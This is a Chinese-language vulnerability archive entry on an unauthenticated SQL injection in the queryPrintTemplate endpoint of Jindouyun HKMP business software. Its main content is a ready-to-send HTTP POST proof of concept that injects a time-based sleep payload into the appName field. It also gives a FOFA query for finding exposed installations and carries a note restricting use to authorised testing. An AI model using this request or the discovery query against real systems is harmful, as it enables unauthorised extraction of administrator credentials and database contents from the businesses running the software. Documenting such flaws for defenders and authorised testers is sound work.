---
title: 金斗云HKMP智慧商业软件queryPrintTemplate存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 金斗云HKMP智慧商业软件
published: '2024-08-15'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7957.html
biupoc_url: https://poc.biu.life/ti/XUXgskVIiC03A6agvoMlbqxf8_JJ8VdL_pICxFgjzL0jjIWw9xbzWi1rSWosGSaYnW7jhx1X8VnmzGscEFym_Zp_m8h1Ta7CbR9GMDJEivbDzNLbee2wK9gs6qRo1FtTRA
references: []
---

# 金斗云HKMP智慧商业软件queryPrintTemplate存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XUXgskVIiC03A6agvoMlbqxf8_JJ8VdL_pICxFgjzL0jjIWw9xbzWi1rSWosGSaYnW7jhx1X8VnmzGscEFym_Zp_m8h1Ta7CbR9GMDJEivbDzNLbee2wK9gs6qRo1FtTRA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金斗云HKMP智慧商业软件
- **收录日期**：2024-08-15
- **PoC 状态**：Public

## 描述

金斗云HKMP智慧商业软件是一款综合性的企业管理平台，旨在帮助企业优化业务流程和管理。金斗云HKMP智慧商业软件queryPrintTemplate存在SQL注入漏洞，攻击者可获取数据库敏感信息。

## PoC

```http
# 金斗云HKMP智慧商业软件queryPrintTemplate存在SQL注入漏洞



金斗云HKMP智慧商业软件queryPrintTemplate存在SQL注入漏洞，未经身份验证攻击者可通过该漏洞数据库数据，如管理员账户密码等。



## fofa



```yaml

body="金斗云 Copyright"

```



## poc



```java

POST /admin/configApp/queryPrintTemplate HTTP/1.1

Host: {{Hostname}}

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.159 Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Content-Type: application/json



{"appId":"hkmp","data":{"adminUserCode":"test1234","adminUserName":"test1234","appName":"悟空POS Win版' AND (SELECt 5 from (select(sleep(2)))x) and 'zz'='zz","configGroup":"1","mchId":"0001"},"deviceId":"hkmp","mchId":"hkmp","nonce":3621722933,"sign":"hkmp","timestamp":1719306504}

```
```

独立文件：[`pocs/2024/2024_金斗云hkmp智慧商业软件queryprinttemplate存在sql注入漏洞.http`](../../pocs/2024/2024_金斗云hkmp智慧商业软件queryprinttemplate存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7957.html
- 无
